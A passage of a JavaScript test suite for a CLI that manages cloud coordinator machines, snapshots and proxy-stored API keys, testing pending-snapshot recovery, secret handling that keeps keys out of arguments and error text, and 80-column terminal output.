  assert.ok(t >= 30 * 60_000 && t < 31 * 60_000, `waited ${t} ms`);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, []);
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_PENDING_SNAPSHOT=m_img:sn_new$/m);
  ready = true;
  await main(['image', '--save'], { ...f.deps, ...clk });
  assert.equal(f.log.snapshots.length, 1, 'no second snapshot');
  assert.deepEqual(f.log.killed, ['m_img']);
  assert.doesNotMatch(readFileSync(f.configFile, 'utf8'), /PENDING_SNAPSHOT/);
});

test('interactive image resumes a pending snapshot instead of starting another', async () => {
  let ready = false;
  const f = fixture({ snapStatus: () => (ready ? 'ready' : 'pending') });
  IMG(f);
  let t = 0;
  await assert.rejects(main(['image', '--save'], { ...f.deps, now: () => t, sleep: async (ms) => { t += ms; } }), /still saving/);
  ready = true;
  await main(['image'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) });
  assert.equal(f.log.snapshots.length, 1);
});

// A pending record written by a cloudy-cloud that verified the credential removal carries PENDING_CLEAN.
const PENDING = (f, v = 'm_img:sn_new') => writeFileSync(f.configFile, `CLOUDY_CLOUD_PENDING_SNAPSHOT=${v}\nCLOUDY_CLOUD_PENDING_CLEAN=${v.split(':')[1]}\nSECRET_KEEP=abc\n`, { mode: 0o600 });

test('--save finishes a pending snapshot by id even when its machine is gone, and keeps other config lines', async () => {
  const f = fixture({ snapshot: '' });
  PENDING(f);
  f.deps.sdk.Sandbox.connect = async () => { throw Object.assign(new Error('nope'), { code: 'not_found' }); };
  await main(['image', '--save'], f.deps);
  assert.equal(f.log.snapshots.length, 0);
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.match(cfg, /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
  assert.match(cfg, /^SECRET_KEEP=abc$/m);
  assert.doesNotMatch(cfg, /PENDING/);
  assert.equal(statSync(f.configFile).mode & 0o777, 0o600);
});

test('pending snapshot: only the recorded machine is deleted, not a newer image machine', async () => {
  const f = fixture({ snapshot: '' });
  f.machines.push(f.mk('m_old', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: f.iid }));
  f.machines.push(f.mk('m_new2', 'img-2', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: f.iid }));
  PENDING(f, 'm_old:sn_new');
  await main(['image', '--save'], f.deps);
  assert.deepEqual(f.log.killed, ['m_old']);
});

test('a failed machine delete keeps the pending entry, so the retry only deletes', async () => {
  const f = fixture({ snapshot: '' });
  f.machines.push(f.mk('m_img', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: f.iid }));
  PENDING(f);
  let fails = true;
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => { const sb = await connect(id); const kill = sb.kill; sb.kill = async () => { if (fails) throw new Error('delete failed'); return kill(); }; return sb; };
  await assert.rejects(main(['image', '--save'], f.deps), /delete failed/);
  assert.match(readFileSync(f.configFile, 'utf8'), /PENDING_SNAPSHOT=m_img:sn_new/);
  fails = false;
  await main(['image', '--save'], f.deps);
  assert.equal(f.log.snapshots.length, 0);
  assert.deepEqual(f.log.killed, ['m_img']);
});

test('a snapshot that no longer exists is forgotten; a transient lookup error keeps the entry', async () => {
  const f = fixture({ snapshot: '' });
  PENDING(f);
  f.deps.sdk.Sandbox.getSnapshot = async () => { throw Object.assign(new Error('gone'), { status: 404 }); };
  await assert.rejects(main(['image', '--save'], f.deps), /no longer exists/);
  assert.doesNotMatch(readFileSync(f.configFile, 'utf8'), /PENDING/);
  const g = fixture({ snapshot: '' });
  PENDING(g);
  g.deps.sdk.Sandbox.getSnapshot = async () => { throw new Error('socket hang up'); };
  await assert.rejects(main(['image', '--save'], g.deps), /socket hang up/);
  assert.match(readFileSync(g.configFile, 'utf8'), /PENDING_SNAPSHOT=m_img:sn_new/);
  assert.equal(g.log.snapshots.length, 0);
});

test('a config read error stops the save before any snapshot is made', async () => {
  const f = fixture();
  IMG(f);
  mkdirSync(f.configFile); // reading a directory fails with EISDIR, not ENOENT
  await assert.rejects(main(['image', '--save'], f.deps), /EISDIR/);
  assert.equal(f.log.snapshots.length, 0);
});

test('interactive image saves the reused machine without a sign-in or a spawned shell', async () => {
  const f = fixture();
  IMG(f);
  let spawned = 0;
  await main(['image'], { ...f.deps, tty: true, spawn: () => { spawned++; return { status: 0 }; } });
  assert.equal(spawned, 0);
  assert.equal(f.log.snapshots.length, 1);
  assert.deepEqual(f.log.killed, ['m_img']);
});

// ---- round 1: Next lines, account, attach, narrow ls ----
const withEmail = (email) => JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', email });

test('ui.next: accent arrow on a colour terminal, plain "Next:" otherwise', () => {
  assert.match(plainText(tty().next('cloudycloud coordinator image')), /^ {2}→ Next: cloudycloud coordinator image$/);
  assert.ok(ANSI.test(tty().next('x')));
  assert.equal(makeUi({ tty: false }).next('x'), 'Next: x');
  assert.equal(tty({ NO_COLOR: '1' }).next('x'), '  → Next: x');
});

test('image never writes an account key and drops a leftover one on save', async () => {
  const f = fixture({ auth: [withEmail('me@example.com')] });
  await main(['image'], f.deps);
  const text = readFileSync(f.configFile, 'utf8');
  assert.doesNotMatch(text, /SNAPSHOT_ACCOUNT/);
  assert.match(text, /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_new$/m);
  const g = fixture();
  writeFileSync(g.configFile, 'CLOUDY_CLOUD_SNAPSHOT_ACCOUNT=old@example.com\n');
  await main(['image'], g.deps);
  assert.doesNotMatch(readFileSync(g.configFile, 'utf8'), /SNAPSHOT_ACCOUNT/, 'a leftover account line is dropped on the next save');
});

test('failures give a reason line and one Next line; not-found is neutral', async () => {
  const f = fixture();
  await assert.rejects(main(['stop', 'zzz'], f.deps), (e) => e.neutral === true && e.next === 'cloudycloud coordinator ls' && e.short === 'No coordinator named zzz.' && /^No coordinator named zzz\. List them with: cloudycloud coordinator ls$/.test(e.message));
});

test('attach on a terminal runs the ssh command and returns its exit code; otherwise it prints it', async () => {
  const f = fixture();
  f.machines.push(f.mk('m1', 'coord-a', { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' }));
  let call;
  const code = await main(['attach', 'a'], { ...f.deps, tty: true, spawn: (bin, a, o) => { call = [bin, ...a, o.stdio]; return { status: 3 }; } });
  assert.equal(code, 3);
  assert.equal(call.at(-1), 'inherit');
  assert.ok(call.includes('-t'));
  assert.equal(await main(['attach', 'a'], { ...f.deps, tty: true, spawn: () => ({ status: null, signal: 'SIGTERM' }) }), 143);
  await assert.rejects(main(['attach', 'a'], { ...f.deps, tty: true, spawn: () => ({ error: new Error('spawn ENOENT') }) }), /Could not start npx \(spawn ENOENT\)/);
});

test('ls moves a cramped waiting prompt to a dimmed second line under its row', async () => {
  const f = fixture({ pane: `${WAIT_LINE}\n  1. Yes\n  2. No\n` });
  f.machines.push(f.mk('m1', 'coord-averyveryverylongcoordinatorname', { purpose: 'cloudy-cloud', role: 'coordinator', name: 'averyveryverylongcoordinatorname' }));
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const raw = f.log.out.join('\n'), text = plainText(raw);
  for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
  assert.match(text, /NAME\s+STATE\s+STARTED/);
  assert.match(text, /waiting\n {4}Do you want to read \/data\/tmp\/claude-1000\/brief\.md\?/);
  assert.match(raw, /\u001b\[(?:38;5;245|2)mDo you want to read/); // the prompt line is dimmed
  assert.equal((text.match(/Next: cloudycloud coordinator attach averyvery/g) ?? []).length, 1);
});

test('a pending record without the clean marker is dropped unadopted; a marked one resumes and drops the old account lines', async () => {
  // Legacy pending record (no CLOUDY_CLOUD_PENDING_CLEAN): the snapshot may still hold a sign-in, so it is
  // never saved as the image — the record is dropped but the snapshot and its machine are left alone.
  const g = fixture();
  g.machines.push(g.mk('m_gone', 'img-1', { purpose: 'cloudy-cloud', role: 'coordinator-image', install: g.iid }));
  writeFileSync(g.configFile, 'CLOUDY_CLOUD_PENDING_SNAPSHOT=m_gone:sn_p\nCLOUDY_CLOUD_PENDING_ACCOUNT=kept@example.com\n');
  await assert.rejects(main(['image'], { ...g.deps, tty: true }), /may still contain a Claude sign-in[\s\S]*cloudycloud coordinator image/);
  const gcfg = readFileSync(g.configFile, 'utf8');
  assert.doesNotMatch(gcfg, /SNAPSHOT_ACCOUNT|PENDING/, 'the legacy record and its account line are dropped');
  assert.doesNotMatch(gcfg, /COORDINATOR_SNAPSHOT/, 'the suspect snapshot is never adopted');
  assert.equal(g.log.snapshots.length, 0);
  assert.deepEqual(g.log.killed, [], 'the machine is left alone');
  // A marked pending record resumes: its snapshot is saved and marked clean, the account lines go.
  const h = fixture();
  writeFileSync(h.configFile, 'CLOUDY_CLOUD_SNAPSHOT_ACCOUNT=old@example.com\nCLOUDY_CLOUD_PENDING_SNAPSHOT=m_gone:sn_p\nCLOUDY_CLOUD_PENDING_CLEAN=sn_p\n');
  await main(['image'], { ...h.deps, tty: true });
  const hcfg = readFileSync(h.configFile, 'utf8');
  assert.doesNotMatch(hcfg, /SNAPSHOT_ACCOUNT|PENDING/);
  assert.match(hcfg, /^CLOUDY_CLOUD_COORDINATOR_SNAPSHOT=sn_p$/m);
  assert.match(hcfg, /^CLOUDY_CLOUD_SNAPSHOT_CLEAN=sn_p$/m);
});

test('the auth-status email is never stored, whatever it looks like', async () => {
  for (const bad of ['Display<me@example.org>', 'a\u0000b@example.org', 'a b@example.org', 'me@example.org, you@example.org', 'me@example.com']) {
    const f = fixture({ auth: [withEmail(bad)] });
    await main(['image'], f.deps);
    assert.doesNotMatch(readFileSync(f.configFile, 'utf8'), /SNAPSHOT_ACCOUNT/, bad);
  }
});

test('ls measures wide characters as two cells and never splits one', async () => {
  const { cellWidth, fitCells } = await import('../src/ui.mjs');
  assert.equal(cellWidth('界a'), 3);
  assert.equal(fitCells('界界界界', 6), '界界…');
  assert.equal(fitCells('😀😀😀', 4), '😀…');
  const f = fixture({ pane: `${WAIT_LINE}\n  1. Yes\n  2. No\n` });
  f.machines.push(f.mk('m1', 'coord-x', { purpose: 'cloudy-cloud', role: 'coordinator', name: '界界界界界界界界界界界界' }));
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  for (const l of plainText(f.log.out.join('\n')).split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

// ---- r2: coordinator key self-storage (P1) ----

test('storeSecret calls `instabox secrets set` with the host and the value on stdin only', async () => {
  const { createProvider } = await import('../src/providers/instabox.mjs');
  const calls = [];
  const p = createProvider({ INSTABOX_API_KEY: IBK, PATH: join(mkdtempSync(join(tmpdir(), 'cc-none-')), 'bin') }, { spawn: async (argv, o) => { calls.push({ argv, input: o?.input }); return { code: o?.input === 'bad' ? 1 : 0, stdout: '', stderr: '' }; } });
  await p.storeSecret('CLOUDY_CLOUD_INSTABOX_API_KEY', IBK);
  assert.deepEqual(calls, [{ argv: ['npx', '--yes', 'instabox@latest', 'secrets', 'set', 'CLOUDY_CLOUD_INSTABOX_API_KEY', '--host', 'api.instabox.sh'], input: IBK }]);
  assert.ok(!calls[0].argv.join(' ').includes(IBK), 'the key is never an argument');
  await assert.rejects(p.storeSecret('CLOUDY_CLOUD_INSTABOX_API_KEY', 'bad'), /Could not store/);
  await assert.rejects(p.storeSecret('NOT_A_SECRET', IBK), /no host is known/);
});

test('coordinator image stores the key before it creates the image machine', async () => {
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN';
  const err = [];
  f.deps.stderr = { isTTY: false, write: (x) => err.push(x) };
  await main(['image'], f.deps);
  const set = f.store.calls.filter((s) => s.argv.join(' ').includes('secrets set'));
  assert.equal(set.length, 1);
  assert.equal(set[0].input, IBK);
  assert.equal(f.log.create.length, 1);
  assert.doesNotMatch(f.log.out.join('\n'), /Stored a coordinator copy/); // piped stdout has only the result
  assert.match(err.join(''), /^Stored a coordinator copy of your Instabox key as a proxy secret \(machines see a placeholder\)\.$/m);
});

test('any provider with a storeSecret stores the coordinator key once; a failure keeps the refusal', async () => {
  const provider = createFakeProvider({ FAKE_API_KEY: 'k' });
  provider.log.storeSecrets = [];
  provider.failStore = false;
  provider.storeSecret = async (name, value) => { provider.log.storeSecrets.push({ name, value }); if (provider.failStore) throw new Error('exit 1'); };
  provider.create = async (o) => {
    provider.log.create.push(o);
    return { id: 'm1', name: 'coord-boss', home: '/h', files: { write: async () => {} }, kill: async () => {},
      commands: { run: async () => ({ stdout: '/h', stderr: '', exitCode: 0 }) } };
  };
  const dir = mkdtempSync(join(tmpdir(), 'cc-coord-fake-'));
  const env = { FAKE_API_KEY: 'k', INSTABOX_API_KEY: IBK, CLAUDE_CODE_OAUTH_TOKEN: TOK, CLOUDY_CLOUD_PROXY_SECRETS: 'FAKE_API_KEY,CLAUDE_CODE_OAUTH_TOKEN',
    CLOUDY_CLOUD_COORDINATOR_SNAPSHOT: 'sn_1', CLOUDY_CLOUD_CONFIG: join(dir, 'env'), CLOUDY_CLOUD_PROFILES: join(dir, 'profiles.json') };
  const deps = { provider, env, root: resolve('.'), out: () => {}, sleep: async () => {} };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], deps);
  assert.deepEqual(provider.log.storeSecrets, [{ name: 'CLOUDY_CLOUD_INSTABOX_API_KEY', value: IBK }]);
  assert.deepEqual(provider.log.create[0].secrets.sort(), ['CLOUDY_CLOUD_INSTABOX_API_KEY', 'CLAUDE_CODE_OAUTH_TOKEN', 'FAKE_API_KEY'].sort());
  await main(['start', 'two', '--repo', 'https://github.com/o/r'], deps); // the env records it now: no second store
  assert.equal(provider.log.storeSecrets.length, 1);

  const p2 = createFakeProvider({ FAKE_API_KEY: 'k' });
  p2.log.storeSecrets = [];
  p2.storeSecret = async () => { throw new Error('exit 1'); };
  const env2 = { ...env, CLOUDY_CLOUD_PROXY_SECRETS: 'FAKE_API_KEY,CLAUDE_CODE_OAUTH_TOKEN' }; // a fresh env without the stored name
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r'], { provider: p2, env: env2, root: resolve('.'), out: () => {}, sleep: async () => {} }),
    (e) => e.code === 'key_on_machine_refused' && /workspace-admin Instabox key/.test(e.message) && /setup --more/.test(e.message));
  assert.equal(p2.log.create.length, 0);

  const p3 = createFakeProvider({ FAKE_API_KEY: 'k' }); // a provider with no storeSecret keeps today's refusal
  await assert.rejects(main(['start', 'boss', '--repo', 'https://github.com/o/r'], { provider: p3, env: { ...env, CLOUDY_CLOUD_PROXY_SECRETS: 'FAKE_API_KEY,CLAUDE_CODE_OAUTH_TOKEN' }, root: resolve('.'), out: () => {}, sleep: async () => {} }),
    (e) => e.code === 'key_on_machine_refused' && /INSTABOX_API_KEY is set as a real value/.test(e.message) && /setup --more/.test(e.message));
  assert.equal(p3.log.create.length, 0);
});

// ---- r2: one guidance layer, three-line errors (N1) ----

test('a guided start error renders exactly three lines on a colour terminal, fitted to 80', () => {
  const e = Object.assign(new Error('The coordinator session started but is not working. Its screen shows: limit\nThe machine was deleted.'), {
    local: true, code: 'spend_limit', short: 'The coordinator session started but is not working.', reason: 'screen: spend limit; the machine was deleted', next: 'check the plan at claude.ai, then start boss again' });
  const s = errorScreen(e, tty()), lines = plainText(s).split('\n');
  assert.equal(lines.length, 3);
  assert.match(lines[0], /^ {2}✖ The coordinator session started but is not working\.$/);
  assert.match(lines[1], /^ {4}screen: spend limit; the machine was deleted$/);
  assert.match(lines[2], /^ {2}› check the plan at claude\.ai, then start boss again$/);
  assert.doesNotMatch(s, /What happened|Tell the user/);
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
});

test('errorScreen wraps the short and reason lines whole — never a mid-word cut — and leaves plain stderr unchanged', () => {
  const e = Object.assign(new Error('full message'), { local: true, short: `the ${'problem '.repeat(20)}here`, reason: `the ${'reason '.repeat(30)}line`, next: `cloudycloud coordinator attach ${'a'.repeat(40)}` });
  const lines = plainText(errorScreen(e, tty())).split('\n');
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
  assert.doesNotMatch(lines.join('\n'), /…/, 'nothing is ellipsized');
  assert.match(lines[0], /^ {2}✖ the problem problem/);
  assert.ok(lines.filter((l) => /^ {4}(the )?reason/.test(l)).length > 1, `the reason wraps to more than one line:\n${lines.join('\n')}`);
  const i = lines.findIndex((l) => /→ Next/.test(l)); // a Next command too long for its line drops to the next
  assert.match(lines[i + 1], /^ {4}cloudycloud coordinator attach a{40}$/);
  const off = errorScreen(e, { on: false });
  assert.match(off, /^cloudycloud: full message/);
});

test('a spend-limit start failure shows its screen and machine-readable error stays the same', async () => {
  const f = fixture({ pane: "  You've hit your monthly spend limit\n" });
  const e = await main([...START], f.deps).then(() => { throw new Error('start did not fail'); }, (x) => x);
  assert.equal(e.code, 'spend_limit');
  assert.ok(e.short && e.next, 'the error carries its own lines');
  // our authored words are the cause; the remote pane line is a diagnostic, never a trusted field (#185)
  assert.equal(e.reason, 'the Claude account on the coordinator has hit its spend or usage limit; the machine was deleted');
  assert.match(e.details.join(' '), /screen: .*spend limit/i);
  const lines = plainText(errorScreen(e, tty())).split('\n');
  assert.equal(lines.length, 5); // headline, screen diagnostic, the wrapped cause, one Next
  assert.doesNotMatch(errorScreen(e, tty()), /What happened|Tell the user/);
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
});

test('a recognised SDK error renders our template fields; its own text is a dim diagnostic, never the headline (#185)', async () => {
  const f = fixture();
  f.deps.sdk.Sandbox.create = async () => { throw new Error('rate_limited: too many requests on this account'); };
  const e = await main(START, f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(e.local, true); // a recognised code still renders our error view
  assert.equal(e.short, 'The provider is limiting how fast machines or requests start.');
  assert.equal(e.reason, 'Likely too many agents started at once.');
  assert.match(e.details.join(' '), /rate_limited: too many requests on this account/);
  const s = plainText(errorScreen(e, tty()));
  assert.match(s, /✖ The provider is limiting how fast machines or requests start\./);
  assert.doesNotMatch(s, /✖ rate_limited/);
  assert.match(s, /^ {4}rate_limited: too many requests on this account$/m); // the provider line only as a dim diagnostic
  for (const l of s.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

// ---- r2: start screen order and wrap-proof lines (N2, N3) ----

test('start on a terminal with a waiting prompt: ok, warning, Reach it block, then exactly one final Next', async () => {
  const f = fixture({ pane: 'Do you trust the files in this folder?' });
  f.deps.ui = tty();
  await main(START, f.deps);
  const text = plainText(f.log.out.join('\n')), lines = text.split('\n');
  const at = (re) => lines.findIndex((l) => re.test(l));
  const [iOk, iWarn, iReach, iNext] = [/✔/, /▲/, /Reach it/, /→ Next/].map(at);
  assert.ok(iOk >= 0 && iWarn > iOk && iReach > iWarn && iNext > iReach, text);
  assert.match(lines[iWarn], /The session is waiting on a prompt {2}Do you trust the files in this folder\?/);
  assert.equal(lines.filter((l) => l.trim()).at(-1), '  → Next: cloudycloud coordinator attach boss');
  assert.doesNotMatch(text, /Attach once and accept/); // a shown prompt does not need the note
  assert.equal((text.match(/coordinator attach boss/g) ?? []).length, 2, 'attach NAME appears at most twice');
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
});

test('start on a terminal when the screen cannot be read: warning plus the attach-once hint, ending in Next', async () => {
  const f = fixture();
  const orig = f.deps.sdk.Sandbox.create;
  f.deps.sdk.Sandbox.create = async (t, o) => { const sbx = await orig(t, o); const run = sbx.commands.run;
    sbx.commands.run = async (cmd, ...r) => { if (/capture-pane/.test(cmd)) throw Object.assign(new Error('x'), { code: 'transient' }); return run(cmd, ...r); }; return sbx; };
  f.deps.ui = tty();
  await main(START, f.deps);
  const text = plainText(f.log.out.join('\n')), lines = text.split('\n');
  assert.match(text, /▲ Could not read the session screen to check it started/);
  assert.match(text, /Attach once and accept any trust or Remote Control prompts\./);
  assert.equal(lines.filter((l) => l.trim()).at(-1), '  → Next: cloudycloud coordinator attach boss');
  assert.equal((text.match(/coordinator attach boss/g) ?? []).length, 2);
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
});

test('image --save on a terminal never mentions a signed-in account', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm_img', name: 'img-1', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator-image' } }], auth: [withEmail('me@example.com')] });
  f.machines[0].metadata.install = f.iid;
  f.deps.ui = tty();
  await main(['image', '--save'], f.deps);
  const lines = plainText(f.log.out.join('\n')).split('\n');
  assert.match(lines[0], /^ {2}✔ Saved snapshot sn_new {2}the image machine is deleted$/);
  assert.doesNotMatch(lines.join('\n'), /signed in as|account/i);
  for (const l of lines) assert.ok(cellWidth(l) <= 80, l);
});

test('stop on a terminal keeps its hints inside 80 cells', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  f.deps.ui = tty();
  await main(['stop', 'a'], f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.match(text, /✔ Deleted coordinator a/);
  assert.match(text, /Its workers keep running until their own deadline\./);
  assert.match(text, /List machines: cloudycloud machines/);
  for (const l of text.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

// ---- r2: status and ls (N6-N8) ----

test('status on a terminal shows "no prompt waiting", and a waiting prompt in warn colour', async () => {
  const f = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  f.deps.ui = tty();
  await main(['status', 'a'], f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.match(text, /Screen\s+no prompt waiting/);
  assert.match(text, /Attach with: cloudycloud coordinator attach a/);

  const g = fixture({ pane: `${WAIT_LINE}\n  1. Yes\n  2. No`, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  g.deps.ui = tty();
  await main(['status', 'a'], g.deps);
  const raw = g.log.out.join('\n'), plain = plainText(raw);
  assert.match(raw, /\u001b\[33mDo you want to read/); // the prompt text itself is the warn colour
  assert.match(plain, /Screen\s+waiting on a prompt: Do you want to read/);
  assert.match(plain, /→ Next: cloudycloud coordinator attach a/);
  for (const l of plain.split('\n')) assert.ok(cellWidth(l) <= 80, l);
});

test('ls drops the absolute date from DELETES for every row when one is never deleted; piped TSV is unchanged', async () => {
  const machines = [
    { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), machine: { deleteAt: new Date(Date.now() + 2 * 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } },
    { sandboxId: 'm2', name: 'coord-b', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'b' } }];
  const f = fixture({ machines });
  f.deps.ui = tty();
  await main(['ls'], f.deps);
  const text = plainText(f.log.out.join('\n'));
  assert.match(text, /never/);
  assert.doesNotMatch(text, /\d{4}-\d\d-\d\dT\d\d:\d\dZ/, 'no absolute deletion date anywhere');
  const g = fixture({ machines });
  await main(['ls'], g.deps);
  const tsv = g.log.out.join('\n');
  assert.match(tsv, /NAME\tSTATE\tCREATED\tMACHINE\tDELETES\tWAITING/);
  assert.match(tsv, /\d{4}-\d\d-\d\dT/, 'the ISO date stays in the TSV');
});

test('every coordinator screen fits 80 cells at cols=80 (colour)', async () => {
  const check = (label, out) => { for (const l of plainText(out).split('\n')) assert.ok(cellWidth(l) <= 80, `${label}: ${JSON.stringify(l)}`); };
  for (const [label, pane] of [['start clean', ''], ['start waiting', 'Do you trust the files in this folder?']]) {
    const f = fixture({ pane }); f.deps.ui = tty();
    await main(START, f.deps); check(label, f.log.out.join('\n'));
  }
  const long = fixture({ pane: 'Do you trust the files in this folder?' }); long.deps.ui = tty();
  await main(['start', 'averyveryveryveryveryveryveryveryverylong0'.slice(0, 40), '--repo', 'https://github.com/o/r'], long.deps); check('start long name', long.log.out.join('\n'));
  const sk = fixture(); sk.deps.ui = tty(); sk.deps.env.OPENROUTER_API_KEY = PROV;
  sk.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLOUDY_CLOUD_INSTABOX_API_KEY,CLAUDE_CODE_OAUTH_TOKEN'; // OPENROUTER stays a plain value: skipped
  await main(START, sk.deps); check('start skipped keys', sk.log.out.join('\n'));
  const im = fixture(); im.deps.ui = tty(); await main(['image'], im.deps); check('image ready', im.log.out.join('\n'));
  const lm = fixture({ pane: `${WAIT_LINE}\n  1. Yes`, machines: [
    { sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), machine: { deleteAt: new Date(Date.now() + 3600e3).toISOString() }, metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } },
    { sandboxId: 'm2', name: 'coord-averyveryverylongcoordinatorname', state: 'stopped', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'averyveryverylongcoordinatorname' } }] });
  lm.deps.ui = tty(); await main(['ls'], lm.deps); check('ls', lm.log.out.join('\n'));
  const le = fixture(); le.deps.ui = tty(); await main(['ls'], le.deps); check('ls empty', le.log.out.join('\n'));
  for (const [label, pane] of [['status waiting', `${WAIT_LINE}\n  1. Yes`], ['status clean', '']]) {
    const f = fixture({ pane, machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
    f.deps.ui = tty(); await main(['status', 'a'], f.deps); check(label, f.log.out.join('\n'));
  }
  const st = fixture({ machines: [{ sandboxId: 'm1', name: 'coord-a', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'a' } }] });
  st.deps.ui = tty(); await main(['stop', 'a'], st.deps); check('stop', st.log.out.join('\n'));
  const sv = fixture({ machines: [{ sandboxId: 'm_img', name: 'img-1', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator-image' } }], auth: [withEmail('me@example.com')] });
  sv.machines[0].metadata.install = sv.iid;
  sv.deps.ui = tty(); await main(['image', '--save'], sv.deps); check('image --save', sv.log.out.join('\n'));
  check('errorScreen', errorScreen(Object.assign(new Error('m'), { local: true, short: 'The coordinator session started but is not working.', reason: 'screen: spend limit; the machine was deleted', next: 'check the plan at claude.ai, then start boss again' }), tty()));
});

// ---- r2 review: remote-checked coordinator-key store, failure surface, script-stable output ----

const noStore = (f) => f.store.calls.filter((s) => s.argv.join(' ').includes('secrets set'));
const storeErr = (f) => { const e = []; f.deps.stderr = { isTTY: false, write: (x) => e.push(x) }; return e; };

test('listSecrets lists the org secret names through `instabox secrets ls --json`', async () => {
  const { createProvider } = await import('../src/providers/instabox.mjs');
  const calls = [];
  const p = createProvider({ INSTABOX_API_KEY: IBK, PATH: join(mkdtempSync(join(tmpdir(), 'cc-none-')), 'bin') }, { spawn: async (argv) => { calls.push(argv); return { code: 0, stdout: JSON.stringify([{ name: 'GH_TOKEN' }, { name: 'CLOUDY_CLOUD_INSTABOX_API_KEY', hosts: ['api.instabox.sh'] }, { name: 'OTHER' }]), stderr: '' }; } });
  const names = await p.listSecrets();
  assert.deepEqual(calls, [['npx', '--yes', 'instabox@latest', 'secrets', 'ls', '--json']]);
  assert.ok(names.has('CLOUDY_CLOUD_INSTABOX_API_KEY') && names.has('GH_TOKEN'));
  assert.ok(!names.has('not-there'));
  const fail = createProvider({ INSTABOX_API_KEY: IBK, PATH: join(mkdtempSync(join(tmpdir(), 'cc-none-')), 'bin') }, { spawn: async () => ({ code: 1, stdout: '', stderr: 'denied' }) });
  await assert.rejects(fail.listSecrets(), /Could not list/);
  const bad = createProvider({ INSTABOX_API_KEY: IBK, PATH: join(mkdtempSync(join(tmpdir(), 'cc-none-')), 'bin') }, { spawn: async () => ({ code: 0, stdout: 'not json', stderr: '' }) });
  await assert.rejects(bad.listSecrets(), /Could not read/);
});

test('storeSecret failure carries the scrubbed CLI detail, never the key', async () => {
  const { createProvider } = await import('../src/providers/instabox.mjs');
  const p = createProvider({ INSTABOX_API_KEY: IBK, PATH: join(mkdtempSync(join(tmpdir(), 'cc-none-')), 'bin') }, { spawn: async () => ({ code: 1, stdout: '', stderr: `403 missing_scope for ${IBK}` }) });
  await assert.rejects(p.storeSecret('CLOUDY_CLOUD_INSTABOX_API_KEY', IBK), (e) => {
    assert.match(e.message, /missing_scope/);
    assert.ok(!e.message.includes(IBK), 'the key value is scrubbed');
    return true;
  });
});

test('a remote secret links the local name without storing; a stale local name is repaired by storing', async () => {
  // Present remotely but missing locally: only the name is recorded, no secrets set runs.
  const f = fixture();
  f.deps.env.CLOUDY_CLOUD_PROXY_SECRETS = 'CLAUDE_CODE_OAUTH_TOKEN,OPENROUTER_API_KEY';
  f.deps.env.CLAUDE_CODE_OAUTH_TOKEN = TOK;
  f.store.remote = ['CLOUDY_CLOUD_INSTABOX_API_KEY', 'CLAUDE_CODE_OAUTH_TOKEN'];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(noStore(f).length, 0, 'no overwrite of the other laptop’s secret');
  assert.ok(f.store.calls.some((s) => s.argv.join(' ').includes('secrets ls --json')));
  assert.equal(f.log.create.length, 1);
  assert.ok(f.log.fetches.find((x) => x.method === 'PATCH').body.includes('CLOUDY_CLOUD_INSTABOX_API_KEY'), 'the name is attached');
  assert.match(readFileSync(f.configFile, 'utf8'), /^CLOUDY_CLOUD_PROXY_SECRETS=.*CLOUDY_CLOUD_INSTABOX_API_KEY/m);
  // A stale local name with no remote secret is repaired: the key is stored.
